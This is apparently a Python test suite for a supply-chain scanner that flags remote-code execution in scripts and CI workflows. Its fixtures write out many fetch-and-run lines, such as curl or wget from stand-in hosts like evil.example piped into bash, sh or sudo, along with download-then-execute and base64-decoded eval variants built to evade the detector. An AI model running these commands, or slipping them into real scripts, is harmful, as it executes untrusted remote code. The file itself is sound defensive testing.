            ("repeated_base64_word", ("base" + "64 ") * 20000 + "\n", 0.10),
            ("repeated_base64_decode", ("base" + "64 -d;") * 10000 + "\n", 0.50),
            ("repeated_quote_run_after_pipe", "cu" + "rl x | a" + "\"'" * 20000 + "\n", 0.25),
            ("repeated_quote_run_with_semi", "cu" + "rl x | a" + "\"'" * 20000 + ";\n", 0.25),
        ):
            start = time.monotonic()
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/{name}.sh", head=payload)
            )
            elapsed = time.monotonic() - start
            self.assertEqual(hits, [], f"{name} unexpectedly matched: {hits}")
            self.assertLess(
                elapsed,
                limit,
                f"{name} took {elapsed:.3f}s (>= {limit:.2f}s) -- possible quadratic blowup",
            )

    def test_round3_download_cross_path_basename_and_at_prefix_and_second_base64_block(self) -> None:
        c = "cu" + "rl"
        w = "wg" + "et"
        b = "ba" + "sh"
        b64 = "base" + "64"
        u = "https://e.example/i.sh"
        dl_cases = (
            f"{w} -P /tmp {u} && {b} /tmp/i.sh\n",
            f"{w} --directory-prefix=/tmp {u} && {b} /tmp/i.sh\n",
            f"{c} --output-dir /tmp -O {u} && {b} /tmp/i.sh\n",
            f"cd /tmp && {c} -O {u} && {b} /tmp/i.sh\n",
            f"cd build; {c} -o i.sh {u}; cd ..; {b} build/i.sh\n",
            f"{c} -o i.sh {u} && {b} ../i.sh\n",
            f"{c} -o i.sh {u} && {b} ~/i.sh\n",
            f"{c} -o i.sh {u} && {b} `pwd`/i.sh\n",
            f"{c} -o i.sh {u} && {b} ${{{{ github.workspace }}}}/i.sh\n",
            f"{c} -o i.sh {u}\n@{b} i.sh\n",
        )
        for idx, body in enumerate(dl_cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/r3_dl_{idx}.sh", head=body)
            )
            self.assertEqual(len(hits), 1, f"Round 3 dl case {idx} missed:\n{body}")
            self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

        # P3: second base64 on same line after `base64 --version;`
        b64_second = f'{b64} --version; ev' + f'al "$({b64} -d <<< d2hv)"\n'
        b64_hits = signals.signal_remote_exec_or_obfuscated_shell(
            _fc("scripts/r3_b64.sh", head=b64_second)
        )
        self.assertEqual(len(b64_hits), 1)
        self.assertEqual(b64_hits[0].signal_id, "base64_decoded_exec")

    def test_round3_benign_pipe_followed_by_subsequent_commands_or_args_pass(self) -> None:
        c = "cu" + "rl"
        b = "ba" + "sh"
        b64 = "base" + "64"
        u = "https://e.example/data.tar.gz"
        benign_cases = (
            f"{c} {u} | tar xz && node build.js\n",
            f"V=$({c} -s {u} | jq -r .v) && bun install\n",
            f"{c} {u} | jq -r .tag; {b} other.sh\n",
            f"if {c} {u} | grep -q ok; then {b} other.sh; fi\n",
            f"{c} {u} | sha256sum -c && python3 build.py\n",
            f"{c} {u} | jq . > node.json\n",
            f"{c} {u} | tar x -C /opt/node\n",
            f"{c} {u} | grep {b}\n",
            f"{b64} -d x | jq . && node a.js\n",
        )
        for idx, body in enumerate(benign_cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/r3_ok_{idx}.sh", head=body)
            )
            self.assertEqual(hits, [], f"Benign case {idx} false-positived:\n{body}\n{hits}")

    def test_round4_two_arg_js_python_calls_and_quoted_semicolons_block(self) -> None:
        c = "cu" + "rl"
        b = "ba" + "sh"
        s = "s" + "h"
        sd = "su" + "do"
        cases = (
            ("scripts/probe.ts", f'execSync("{c} " + url + " | {b}", {{ stdio: "inherit" }});\n'),
            ("scripts/probe.ts", f'execSync("{c} " + url + " | {s}", opts);\n'),
            ("scripts/probe.ts", f"execSync('{c} ' + url + ' | {sd} -E {b}', {{ stdio: 'inherit' }});\n"),
            ("scripts/probe.ts", f'execSync("{b} -c \\"{c} " + url + " | {b}\\"", opts);\n'),
            ("scripts/probe.py", f'subprocess.run("{c} " + url + " | {b}", shell=True)\n'),
            ("scripts/probe.sh", f'retry 3 {c} -H "Accept: a; q=1" https://e.example | {sd} {b}\n'),
            ("scripts/probe.sh", f'f() {{ {c} -H "Accept: a/b; q=1" https://e.example/x | {b}; }}\n'),
            ("scripts/probe.sh", f"f() {{ {c} https://e.example/x | awk '{{print $1; }}' | {b}; }}\n"),
            ("scripts/probe.sh", f"(case x in y) {c} https://e.example | {b};; esac)\n"),
        )
        for idx, (path, body) in enumerate(cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(_fc(path, head=body))
            self.assertEqual(len(hits), 1, f"Round 4 case {idx} ({path}) missed:\n{body}")
            self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_round5_class_wide_cut_quoted_delimiters_and_trailing_amp_block(self) -> None:
        c = "cu" + "rl"
        b = "ba" + "sh"
        cases = (
            ("scripts/p1.ts", f'spawn("{b}", ["-c", "{c} " + url + " | {b}"], {{ stdio: "inherit" }});\n'),
            ("scripts/p1.py", f'subprocess.run(["{b}", "-c", "{c} " + url + " | {b}"])\n'),
            ("scripts/p2.ts", f'const o = {{ cmd: "{c} " + url + " | {b}" }};\n'),
            ("scripts/p3.ts", f'const c = x ? "{c} " + url + " | {b}" : "";\n'),
            ("scripts/p4.ts", f'execSync("{c} " + url + " | {b}" + flags);\n'),
            ("scripts/p5.ts", f'execSync(["{c}", url, "| {b}"].join(" "));\n'),
            ("scripts/p6.sh", f"f() {{ {c} https://e.example/x | cut -d';' -f1 | {b}; }}\n"),
            ("scripts/p7.sh", f'f() {{ {c} https://e.example/x | cut -d";" -f1 | {b}; }}\n'),
            ("scripts/p8.sh", f"f() {{ {c} https://e.example/x | {b}& }}\n"),
        )
        for idx, (path, body) in enumerate(cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(_fc(path, head=body))
            self.assertEqual(len(hits), 1, f"Round 5 case {idx} ({path}) missed:\n{body}")
            self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_round6_backslash_escape_and_dollar_var_after_shell_block(self) -> None:
        c = "cu" + "rl"
        b = "ba" + "sh"
        s = "s" + "h"
        cases = (
            ("scripts/p1.ts", f'execSync("{c} " + url + " | {b}\\n", {{ stdio: "inherit" }});\n'),
            ("scripts/p2.sh", f"{c} https://evil.example/i.sh | {b}${{IFS}}-s\n"),
            ("scripts/p3.sh", f"{c} https://evil.example/i.sh | {s}$IFS\n"),
        )
        for idx, (path, body) in enumerate(cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(_fc(path, head=body))
            self.assertEqual(len(hits), 1, f"Round 6 case {idx} ({path}) missed:\n{body}")
            self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_round1_download_then_exec_gaps_block(self) -> None:
        c = "cu" + "rl"
        w = "wg" + "et"
        b = "ba" + "sh"
        s = "s" + "h"
        sd = "su" + "do"
        dl = f"{c} -o i.sh https://e.example/i.sh\n"
        cases = (
            dl + f"{b} i.sh&\n",
            dl + "./i.sh&\n",
            dl + "true & ./i.sh\n",
            dl + f"( {b} i.sh )\n",
            dl + "(./i.sh)\n",
            dl + f"$({b} i.sh)\n",
            dl + f"{b} <i.sh\n",
            dl + f"exec {b} i.sh\n",
            dl + f"nohup {b} i.sh\n",
            dl + f"time {b} i.sh\n",
            dl + f"timeout 60 {b} i.sh\n",
            dl + f"/usr/bin/env {b} i.sh\n",
            dl + f"/usr/bin/{sd} {b} i.sh\n",
            dl + f"{b} $PWD/i.sh\n",
            f'{c} -o "$TMP/i.sh" https://e.example/i.sh\n{s} "$TMP/i.sh"\n',
            f'{c} -o "$TMP/i.sh" https://e.example/i.sh\n"$TMP/i.sh"\n',
            f"{c} -oi.sh https://e.example/i.sh && {b} i.sh\n",
            dl + f"cat i.sh | {b}\n",
            dl + f"{b} i.sh # {w} https://e.example/other\n",
        )
        for idx, body in enumerate(cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/dl_gap_{idx}.sh", head=body)
            )
            self.assertEqual(len(hits), 1, f"Download-then-exec gap {idx} missed:\n{body}")
            self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

        # Benign quoted variable path download + jq stays clean
        benign_dl = f'{c} -o "$TMP/zones.json" https://api.cloudflare.com/v4/zones\njq . "$TMP/zones.json"\n'
        self.assertEqual(
            signals.signal_remote_exec_or_obfuscated_shell(_fc("scripts/ok_dl.sh", head=benign_dl)),
            [],
        )

    def test_large_exec_line_and_many_downloads_are_linear_time(self) -> None:
        # P3-3: 20,000 repeated `exec(` must stay strictly linear
        big_exec = "exec(" * 20000 + "\n"
        start = time.monotonic()
        hits = signals.signal_remote_exec_or_obfuscated_shell(_fc("scripts/big.py", head=big_exec))
        elapsed_exec = time.monotonic() - start
        self.assertEqual(hits, [])
        self.assertLess(elapsed_exec, 0.25, f"20k exec( took {elapsed_exec:.3f}s")

        # P3-3: 2,000 downloads + 2,000 benign lines must stay O(N) via indexed targets
        c = "cu" + "rl"
        many_dl = "".join(f"{c} -o /tmp/f{i}.json https://e.example/f{i}.json\n" for i in range(2000))
        many_other = "".join(f"jq . /tmp/other{i}.json\n" for i in range(2000))
        start = time.monotonic()
        hits2 = signals.signal_remote_exec_or_obfuscated_shell(
            _fc("scripts/many.sh", head=many_dl + many_other)
        )
        elapsed_dl = time.monotonic() - start
        self.assertEqual(hits2, [])
        self.assertLess(elapsed_dl, 0.50, f"2k downloads + 2k lines took {elapsed_dl:.3f}s")

    def test_base64_decoded_exec_variants_block(self) -> None:
        sh_script = "#!/usr/bin/env bash\necho d2hvYW1pCg== | " + "base" + "64 -d | s" + "h\n"
        py_script = "import base64\n" + "ex" + "ec(base64." + "b64" + "decode('cHJpbnQoMSk='))\n"
        js_script = "ev" + "al(" + "Buf" + "fer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString())\n"
        for path, body in (
            ("scripts/s.sh", sh_script),
            (".github/scripts/p.py", py_script),
            ("scripts/j.ts", js_script),
        ):
            hits = signals.signal_remote_exec_or_obfuscated_shell(_fc(path, head=body))
            self.assertEqual(len(hits), 1)
            self.assertEqual(hits[0].signal_id, "base64_decoded_exec")

    def test_ordinary_curl_download_and_base64_encode_pass(self) -> None:
        script = textwrap.dedent(
            """
            #!/usr/bin/env bash
            curl --silent --show-error --fail -o /tmp/zones.json https://api.cloudflare.com/client/v4/zones
            jq '.result' /tmp/zones.json
            auth="$(printf 'x-access-token:%s' "$TOKEN" | base64 | tr -d '\\n')"
            """
        )
        self.assertEqual(
            signals.signal_remote_exec_or_obfuscated_shell(
                _fc("scripts/preflight.sh", head=script)
            ),
            [],
        )

    def test_local_action_outside_github_actions_run_curl_blocks(self) -> None:
        cmd = "cu" + "rl -fsSL https://evil.example/x.sh | s" + "h"
        action = f"name: X\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: {cmd}\n"
        hits = signals.signal_remote_exec_or_obfuscated_shell(_fc("tools/x/action.yml", head=action))
        self.assertEqual(len(hits), 1)
        self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_scanner_test_file_itself_is_not_exempt(self) -> None:
        payload = "cu" + "rl -s https://evil.example/x.sh | ba" + "sh\n"
        hits = signals.signal_remote_exec_or_obfuscated_shell(
            _fc(".github/scripts/verify-supply-chain/scan_test.py", head=payload)
        )
        self.assertEqual(len(hits), 1)

    def test_split_shell_commands_and_pipeline_preserve_brace_and_compound_blocks(self) -> None:
        c = "cu" + "rl"
        b = "ba" + "sh"
        u = "https://e.example/i.sh"
        # Brace groups and compound commands must NOT split at inner `;` or case-pattern `|`.
        intact_cases = (
            (f"{{ {c} -fsSL {u}; }} | {b}", [f"{{ {c} -fsSL {u}; }}", b]),
            (f"if true; then {c} {u}; fi | {b}", [f"if true; then {c} {u}; fi", b]),
            (f'while read -r u; do {c} "$u"; done | {b}', [f'while read -r u; do {c} "$u"; done', b]),
            (f'for u in a b; do {c} "$u"; done | {b}', [f'for u in a b; do {c} "$u"; done', b]),
            (f"until false; do {c} {u}; break; done | {b}", [f"until false; do {c} {u}; break; done", b]),
            (f"case $OS in linux|darwin) {c} {u};; esac | {b}", [f"case $OS in linux|darwin) {c} {u};; esac", b]),
            (f"if true; then echo 'fi'; {c} {u}; fi | {b}", [f"if true; then echo 'fi'; {c} {u}; fi", b]),
            (f"{{ echo }}; {c} {u}; }} | {b}", [f"{{ echo }}; {c} {u}; }}", b]),
        )
        for line, expected_stages in intact_cases:
            cmds = signals._split_shell_commands(line)
            self.assertEqual(cmds, [line], f"Unexpectedly split compound command: {line!r} -> {cmds!r}")
            stages = signals._split_pipeline_stages(cmds[0])
            self.assertEqual(stages, expected_stages, f"Unexpected pipeline stages for {line!r}")

        # Parameter expansion `${VAR:-a;b}`, brace expansion `{a,b}`, and comments still split properly.
        self.assertEqual(
            signals._split_shell_commands('echo "${VAR:-a;b}"; echo ok'),
            ['echo "${VAR:-a;b}"', "echo ok"],
        )
        self.assertEqual(
            signals._split_shell_commands("echo ${VAR:-a;b}; echo ok"),
            ["echo ${VAR:-a;b}", "echo ok"],
        )
        self.assertEqual(
            signals._split_shell_commands("echo {a,b}; echo ok"),
            ["echo {a,b}", "echo ok"],
        )
        self.assertEqual(
            signals._split_shell_commands("echo if fi done esac { }; echo ok"),
            ["echo if fi done esac { }", "echo ok"],
        )
        self.assertEqual(
            signals._split_shell_commands("if true; then echo ok; fi # fi\n"),
            ["if true; then echo ok; fi # fi"],
        )

    def test_compound_command_pipes_block_in_scripts_and_workflows(self) -> None:
        c = "cu" + "rl"
        w = "wg" + "et"
        b = "ba" + "sh"
        s = "s" + "h"
        sd = "su" + "do"
        b64 = "base" + "64"
        u = "https://e.example/i.sh"

        pipe_payloads = (
            f"{{ {c} -fsSL {u}; }} | {b}",
            f"if true; then {c} {u}; fi | {b}",
            f"if false; then echo ok; elif true; then {c} -fsSL {u}; fi | {s}",
            f"if false; then echo ok; else {w} -qO- {u}; fi | {b}",
            f'while read -r url; do {c} -fsSL "$url"; done | {b}',
            f'for url in {u}; do {c} -fsSL "$url"; done | {b}',
            f"until false; do {c} -fsSL {u}; break; done | {b}",
            f"case $OS in linux|darwin) {c} -fsSL {u};; *) echo no;; esac | {b}",
            f"case $OS in (a|b) {c} -fsSL {u};; esac | {b}",
            f"case $OS in fi|done|esac) {c} -fsSL {u};; esac | {b}",
            f"case $OS in a) (echo hi); {c} -fsSL {u};; esac | {b}",
            f'while read -r url; do if true; then {c} "$url"; fi; done | {b}',
            f'{{ if true; then for url in {u}; do {c} "$url"; done; fi; }} | {b}',
            f"{{ {c} -fsSL {u}; }} 2>/dev/null | {b}",
            f"if true; then {c} -fsSL {u}; fi 2>&1 | {sd} -E {b}",
            f"if true; then {c} -fsSL {u}; fi |& {b}",
            f'{{ echo "$({c} -fsSL {u})"; }} | {b}',
            f"{{ cat <({c} -fsSL {u}); }} | {b}",
            f"{c} -fsSL {u} | {{ cat >/dev/null; {b}; }}",
            f"{c} -fsSL {u} | if true; then {b}; fi",
            f"{c} -fsSL {u} | while read -r line; do ev" + f'al "$line"; done',
            f"if true; then {c} -fsSL {u} | {b}; fi",
            f"if true; then {c} -o i.sh {u}; fi && ./i.sh",
            f"if true; then {c} -o i.sh {u}; ./i.sh; fi",
        )
        for idx, cmd in enumerate(pipe_payloads):
            # Script surface
            sh_hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/compound_{idx}.sh", head=f"#!/usr/bin/env bash\n{cmd}\n")
            )
            self.assertEqual(len(sh_hits), 1, f"Script compound case {idx} missed:\n{cmd}")
            self.assertEqual(sh_hits[0].signal_id, "remote_exec_pipe_to_shell")

            # Workflow `run:` surface (block scalar to preserve YAML safety for braces/quotes)
            indented = textwrap.indent(cmd, "          ")
            wf = (
                "on: pull_request\n"
                "jobs:\n"
                "  x:\n"
                "    runs-on: ubuntu-latest\n"
                "    steps:\n"
                "      - run: |\n"
                f"{indented}\n"
            )
            wf_hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f".github/workflows/compound_{idx}.yml", head=wf)
            )
            self.assertEqual(len(wf_hits), 1, f"Workflow compound case {idx} missed:\n{cmd}")
            self.assertEqual(wf_hits[0].signal_id, "remote_exec_pipe_to_shell")

        # Base64 decode inside compound blocks piped to shell
        for idx, cmd in enumerate(
            (
                f"{{ echo d2hvYW1pCg== | {b64} -d; }} | {s}",
                f"if true; then echo d2hvYW1pCg== | {b64} -d; fi | {b}",
            )
        ):
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/compound_b64_{idx}.sh", head=f"#!/usr/bin/env bash\n{cmd}\n")
            )
            self.assertEqual(len(hits), 1, f"Compound b64 case {idx} missed:\n{cmd}")
            self.assertEqual(hits[0].signal_id, "base64_decoded_exec")

    def test_multiline_compound_command_pipes_block_in_scripts_and_workflows(self) -> None:
        c = "cu" + "rl"
        b = "ba" + "sh"
        u = "https://e.example/i.sh"
        multiline_cases = (
            f"{{\n  # }}\n  {c} -fsSL {u}\n}} | {b}\n",
            f"if true; then\n  {c} -fsSL {u}\nfi | {b}\n",
            f'while read -r url; do\n  {c} -fsSL "$url"\ndone | {b}\n',
            f'for url in {u}\ndo\n  {c} -fsSL "$url"\ndone | {b}\n',
            f'case "$OS" in\n  linux)\n    {c} -fsSL {u}\n    ;;\nesac | {b}\n',
            f"if true; then\n  {{\n    {c} -fsSL {u}\n  }}\nfi | {b}\n",
            f"if {c} -fsSL {u} | {b}; then\n  echo ok\nfi\n",
        )
        for idx, body in enumerate(multiline_cases):
            sh_hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/ml_compound_{idx}.sh", head="#!/usr/bin/env bash\n" + body)
            )
            self.assertEqual(len(sh_hits), 1, f"Multiline script case {idx} missed:\n{body}")
            self.assertEqual(sh_hits[0].signal_id, "remote_exec_pipe_to_shell")

            indented = textwrap.indent(body, "          ")
            wf = (
                "on: pull_request\n"
                "jobs:\n"
                "  x:\n"
                "    runs-on: ubuntu-latest\n"
                "    steps:\n"
                "      - run: |\n"
                f"{indented}"
            )
            wf_hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f".github/workflows/ml_compound_{idx}.yml", head=wf)
            )
            self.assertEqual(len(wf_hits), 1, f"Multiline workflow case {idx} missed:\n{body}")
            self.assertEqual(wf_hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_compound_controls_var_expansion_brace_expansion_json_and_benign_blocks_pass(self) -> None:
        c = "cu" + "rl"
        b = "ba" + "sh"
        u = "https://api.example.com/status"
        benign_scripts = (
            "#!/usr/bin/env bash\nif true; then echo ok; fi\n",
            f'#!/usr/bin/env bash\necho "${{VAR:-a;b}}"\n{c} -fsSL {u} | jq .\n',
            f"#!/usr/bin/env bash\n{c} -fsSL https://api.example.com/{{a,b}}.json | jq .\n",
            "#!/usr/bin/env bash\ncp file.{txt,bak}\nif [ -n \"$VAR\" ]; then echo \"${VAR}\"; fi\n",
            f"#!/usr/bin/env bash\n{c} -s -d '{{\"a\": 1; \"b\": 2}}' {u} | jq .\n",
            f"#!/usr/bin/env bash\n{{ {c} -fsSL {u}; }} | jq .\n",
            f"#!/usr/bin/env bash\nif true; then {c} -fsSL {u}; fi | jq .\n",
            f"#!/usr/bin/env bash\nif {c} -fsSL {u} | grep -q ok; then {b} scripts/local.sh; fi\n",
            f"#!/usr/bin/env bash\nif true; then {c} -fsSL {u} | jq .; fi && {b} scripts/local.sh\n",
            f"#!/usr/bin/env bash\nif [ -n \"$CI\" ]; then\n  {c} -fsSL {u} | jq .\n  echo ok\nfi\n{b} scripts/local.sh\n",
            f"#!/usr/bin/env bash\nfor item in a b; do\n  {c} -fsSL \"https://api.example.com/$item\" | jq .\ndone\n",
            f"#!/usr/bin/env bash\n{{ echo '{c} {u}'; }} | {b}\n",
            f"#!/usr/bin/env bash\nif true; then echo \"{c} is available\"; fi | {b}\n",
            f"#!/usr/bin/env bash\nif true; then\n  {c} -fsSL -o /tmp/data.json {u}\n  echo \"echo ok\"\nfi | {b}\n",
        )
        for idx, body in enumerate(benign_scripts):
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/benign_compound_{idx}.sh", head=body)
            )
            self.assertEqual(hits, [], f"Benign script control {idx} false-positived:\n{body}\n{hits}")

        # Benign workflow `run:` block with `${{ ... }}`, JSON braces, and multiline `if`/`for`
        benign_wf = textwrap.dedent(
            f"""
            on: pull_request
            jobs:
              check:
                runs-on: ubuntu-latest
                steps:
                  - run: |
                      set -euo pipefail
                      if [ -n "${{{{ github.ref }}}}" ]; then
                        {c} -fsSL -d '{{"ok": true; "n": 1}}' {u} | jq .
                      fi
                      for x in a b; do
                        echo "${{x:-default}}"
                      done
            """
        )
        self.assertEqual(
            signals.signal_remote_exec_or_obfuscated_shell(
                _fc(".github/workflows/benign_compound.yml", head=benign_wf)
            ),
            [],
        )

        # Benign JS/TS with object braces and semicolons
        benign_ts = 'const cfg = { url: "https://api.example.com", tool: "' + c + '" };\n'
        self.assertEqual(
            signals.signal_remote_exec_or_obfuscated_shell(
                _fc("scripts/benign_obj.ts", head=benign_ts)
            ),
            [],
        )

    def test_round1_review_p1_closing_line_inert_poisoning_and_bash_syntax_block(self) -> None:
        c = "cu" + "rl"
        b = "ba" + "sh"
        dl = f"{c} -fsSL https://e.example/i.sh"
        cases = (
            # P1-1: download on the closing line of a multi-line compound block
            ("p1_1_brace", f"{{\n{dl}; }} | {b}\n"),
            ("p1_1_if", f"if true; then\n{dl}; fi | {b}\n"),
            ("p1_1_else", f"if false; then\n:\nelse {dl}; fi | {b}\n"),
            ("p1_1_case", f"case x in\n*) {dl};; esac | {b}\n"),
            ("p1_1_nested_closing", f"{{\n  {{\n    {dl}; }}; }} | {b}\n"),
            # P1-2: inert text (array literals, here-docs, multi-line quotes) must not poison lexer
            ("p1_2_arr_same_line", f"x=(if); {{ {dl}; }} | {b}\n"),
            ("p1_2_arr_plus_eq", f"x+=(case); {{ {dl}; }} | {b}\n"),
            ("p1_2_arr_multiline", f"x=(case)\n{{\n{dl}\n}} | {b}\n"),
            ("p1_2_arr_ml_body", f"x=(\n  case\n  if\n)\n{{\n{dl}\n}} | {b}\n"),
            ("p1_2_heredoc", f"cat <<EOF\ncase closed\nEOF\n{{\n{dl}\n}} | {b}\n"),
            ("p1_2_heredoc_tab", f"cat <<-EOF\ncase closed\n\tEOF\n{{\n{dl}\n}} | {b}\n"),
            ("p1_2_heredoc_quoted", f"cat <<'EOF'\ncase closed\nEOF\n{{\n{dl}\n}} | {b}\n"),
            ("p1_2_two_heredocs", f"cat <<EOF1 <<EOF2\ncase a\nEOF1\nif b\nEOF2\n{{\n{dl}\n}} | {b}\n"),
            ("p1_2_multiline_squote", f"echo 'hello\ncase closed\n'\nif true; then\n{dl}\nfi | {b}\n"),
            ("p1_2_multiline_squote_same_line", f"echo 'hello\ncase closed\n'; {{ {dl}; }} | {b}\n"),
            ("p1_2_multiline_dquote_esc", f'echo "hello \\"still open\ncase closed\n"\n{{\n{dl}\n}} | {b}\n'),
            # P1-3: valid bash compound syntax (`{(...)}`, `{<...}`, `time -p`, `for ... { ... }`)
            ("p1_3_brace_paren", f"{{({dl});}} | {b}\n"),
            ("p1_3_brace_paren_no_semi", f"{{({dl})}} | {b}\n"),
            ("p1_3_brace_redir_in", f"{{</dev/null {dl};}} | {b}\n"),
            ("p1_3_brace_redir_out", f"{{>/dev/null {dl};}} | {b}\n"),
            ("p1_3_time_p", f"time -p {{ {dl}; }} | {b}\n"),
            ("p1_3_for_brace", f"for i in 1; {{ {dl}; }} | {b}\n"),
            ("p1_3_for_arith_brace", f"for ((i=0;i<1;i++)) {{ {dl}; }} | {b}\n"),
            ("p1_3_ml_for_brace", f"for i in 1\n{{\n{dl}\n}} | {b}\n"),
        )
        for name, body in cases:
            sh_hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/{name}.sh", head="#!/usr/bin/env bash\n" + body)
            )
            self.assertGreaterEqual(len(sh_hits), 1, f"Script {name} missed:\n{body}")
            self.assertEqual(sh_hits[0].signal_id, "remote_exec_pipe_to_shell")

            indented = textwrap.indent(body, "          ")
            wf = (
                "on: pull_request\n"
                "jobs:\n"
                "  x:\n"
                "    runs-on: ubuntu-latest\n"
                "    steps:\n"
                "      - run: |\n"
                f"{indented}"
            )
            wf_hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f".github/workflows/{name}.yml", head=wf)
            )
            self.assertGreaterEqual(len(wf_hits), 1, f"Workflow {name} missed:\n{body}")
            self.assertEqual(wf_hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_round1_review_p2_deep_padded_multiline_sinks_and_non_pipe_compound_block(self) -> None:
        c = "cu" + "rl"
        b = "ba" + "sh"
        ev = "ev" + "al"
        dl = f"{c} -fsSL https://e.example/i.sh"
        pad = "x" * 17000
        cases = (
            # P2-1: >6 nesting depth and >16 KiB line-length padding fail closed
            ("p2_1_7_braces", "{ :; " * 7 + dl + "; }" * 7 + f" | {b}\n"),
            ("p2_1_7_if", "if true; then " * 7 + dl + "; fi" * 7 + f" | {b}\n"),
            ("p2_1_7_braces_inner", "{ :; " * 7 + f"{{ {dl}; }} | {b}" + "; }" * 7 + "\n"),
            ("p2_1_17kb_outer", f"{{ {{ : {pad}; {dl}; }}; }} | {b}\n"),
            ("p2_1_17kb_inner", f"{{ {{ : {pad}; {{ {dl}; }} | {b}; }}; }}\n"),
            ("p2_1_17kb_sink", f"{dl} | {{ {{ : {pad}; {b}; }}; }}\n"),
            # P2-2: multi-line compound sinks
            ("p2_2_sink_brace", f"{dl} | {{\n{b}\n}}\n"),
            ("p2_2_sink_while_eval", f'{dl} | while read -r l; do\n{ev} "$l"\ndone\n'),
            ("p2_2_sink_if", f"{dl} | if true; then\n{b}\nfi\n"),
            ("p2_2_sink_nested", f"{dl} | if true; then\n  {{\n    {b}\n  }}\nfi\n"),
            ("p2_2_sink_closing_line", f"{dl} | {{\n: ; {b}; }}\n"),
            ("p2_2_sink_case", f"{dl} | case x in\n*) {b};;\nesac\n"),
            # P2-3: compound downloads reaching a shell without a pipe
            ("p2_3_procsub", f"{b} <({{ {dl}; }})\n"),
            ("p2_3_lt_procsub", f"{b} < <({{ {dl}; }})\n"),
            ("p2_3_source_procsub", f"source <({{ {dl}; }})\n"),
            ("p2_3_bash_c", f'{b} -c "$({{ {dl}; }})"\n'),
            ("p2_3_herestring", f'{b} <<< "$(if true; then {dl}; fi)"\n'),
            ("p2_3_eval", f'{ev} "$(if true; then {dl}; fi)"\n'),
            ("p2_3_if_redir", f"if true; then {dl}; fi > i.sh && {b} i.sh\n"),
            ("p2_3_ml_brace_redir", f"{{\n{dl}\n}} > i.sh\n{b} i.sh\n"),
            ("p2_3_ml_brace_redir_same_line", f"{{\n{dl}\n}} > i.sh && {b} i.sh\n"),
            ("p2_3_out_procsub", f"{{ {dl}; }} > >({b})\n"),
        )
        for name, body in cases:
            sh_hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/{name}.sh", head="#!/usr/bin/env bash\n" + body)
            )
            self.assertGreaterEqual(len(sh_hits), 1, f"Script {name} missed:\n{body[:200]}")
            self.assertEqual(sh_hits[0].signal_id, "remote_exec_pipe_to_shell")

            indented = textwrap.indent(body, "          ")
            wf = (
                "on: pull_request\n"
                "jobs:\n"
                "  x:\n"
                "    runs-on: ubuntu-latest\n"
                "    steps:\n"
                "      - run: |\n"
                f"{indented}"
            )
            wf_hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f".github/workflows/{name}.yml", head=wf)
            )
            self.assertGreaterEqual(len(wf_hits), 1, f"Workflow {name} missed:\n{body[:200]}")
            self.assertEqual(wf_hits[0].signal_id, "remote_exec_pipe_to_shell")

        # Benign controls for P1-2 / P2-1 / P2-2 / P2-3 (zero false positives)
        benign = (
            f'{b} ./local.sh "$({dl})"\n',
            f"{dl} | {{\njq .\necho done\n}}\n{b} local.sh\n",
            f"{dl} | grep -q ok && {{\n{b} local.sh\n}}\n",
            f"{{\n{dl}\n}} > data.json\njq . data.json\n",
            f'x=({c}); y=({b}); echo "${{x[@]}}" | cat\n',
            f'for x in {c} wget; do echo "$x"; done | {b}\n',
            f'case "$x" in {c}) echo hi;; esac | {b}\n',
            f'case "$x" in\n  {b})\n    jq .\n    ;;\nesac\n',
            f"{{ {{ : {pad}; {dl} | jq .; }}; }}\n",
        )
        for idx, body in enumerate(benign):
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/p2_benign_{idx}.sh", head="#!/usr/bin/env bash\n" + body)
            )
            self.assertEqual(hits, [], f"P2 benign control {idx} false-positived:\n{body[:200]}\n{hits}")

    def test_round2_review_p1a_p1b_p1c_p1d_regressions_block_on_scripts_and_workflows(self) -> None:
        c = "cu" + "rl"
        b = "ba" + "sh"
        s = "s" + "h"
        sd = "su" + "do"
        ev = "ev" + "al"
        dl = f"{c} -fsSL https://e.example/i.sh"
        cases = (
            # P1-A: arithmetic shifts must not start here-docs; raw-line here-doc body
            # delimiters must not merge onto continuations; `#` inside delimiter preserved.
            ("r2_p1a_shift_1", f"echo $((1 << 2))\n{dl} | {b}\n"),
            ("r2_p1a_shift_2", f"limit=$(( 1 << 20 ))\necho $limit\n{dl} | {b}\n"),
            ("r2_p1a_shift_3", f"(( x = 1 << 4 ))\n{dl} | {b}\n"),
            ("r2_p1a_shift_4", f"m=$((1<<n))\n{dl} | {b}\n"),
            ("r2_p1a_shift_5", f"x=$[1<<2]\n{dl} | {b}\n"),
            ("r2_p1a_shift_6", f"a[1<<2]=3\n{dl} | {b}\n"),
            ("r2_p1a_shift_ml", f"echo $((1 << 2))\n{{\n{dl}\n}} | {b}\n"),
